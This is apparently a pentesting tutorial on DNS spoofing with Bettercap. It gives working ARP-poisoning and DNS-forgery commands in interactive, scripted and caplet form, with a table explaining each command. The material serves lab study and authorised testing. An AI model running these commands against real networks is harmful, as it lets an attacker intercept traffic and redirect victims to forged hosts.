# DNS Spoofing — Bettercap

Bettercap is the modern successor to Ettercap, built around a modular, scriptable caplet system and a REST/web UI. It is more actively maintained and is now the preferred tool in most engagements.

## Interactive CLI

Launch:

```bash
sudo bettercap -iface eth0
```

Inside the Bettercap interactive shell:

```
net.probe on
net.recon on
set arp.spoof.targets 192.168.1.10
arp.spoof on
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 192.168.1.50
dns.spoof on
```

## Command-by-command breakdown

| Command | Meaning |
|---|---|
| `net.probe on` | Actively sends ARP/mDNS probes to populate the host list faster than passive discovery alone. |
| `net.recon on` | Passive network reconnaissance; continuously updates the discovered host list as traffic is seen. |
| `set arp.spoof.targets 192.168.1.10` | Restricts ARP spoofing to this victim only. Omitting this targets the entire subnet — useful for a controlled lab, dangerous and noisy on a real engagement. |
| `arp.spoof on` | Starts the ARP poisoning module (Bettercap's equivalent of Ettercap's `-M arp:remote`; it automatically spoofs both the victim and the gateway). |
| `set dns.spoof.domains example.com, *.example.com` | Comma-separated list of domains the module should intercept and answer for. Without this set, `dns.spoof` answers *every* query, which is noisy and easy to detect. |
| `set dns.spoof.address 192.168.1.50` | The IP address returned in forged responses. If omitted, Bettercap defaults to the attacker's own IP. |
| `dns.spoof on` | Activates the spoofing module. |

## Non-interactive (scripted) form

Useful for repeatable lab runs:

```bash
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 192.168.1.10; set dns.spoof.domains example.com; set dns.spoof.address 192.168.1.50; net.probe on; arp.spoof on; dns.spoof on"
```

`-eval "..."` runs the given sequence of Bettercap commands immediately on startup, semicolon-separated, instead of requiring manual entry into the interactive shell.

## Caplet form (recommended for a reusable, documented lab setup)

Create `dns-spoof.cap`:

```
set arp.spoof.targets 192.168.1.10
set dns.spoof.domains example.com, *.example.com
set dns.spoof.address 192.168.1.50
net.probe on
arp.spoof on
dns.spoof on
```

Run with:

```bash
sudo bettercap -iface eth0 -caplet dns-spoof.cap
```
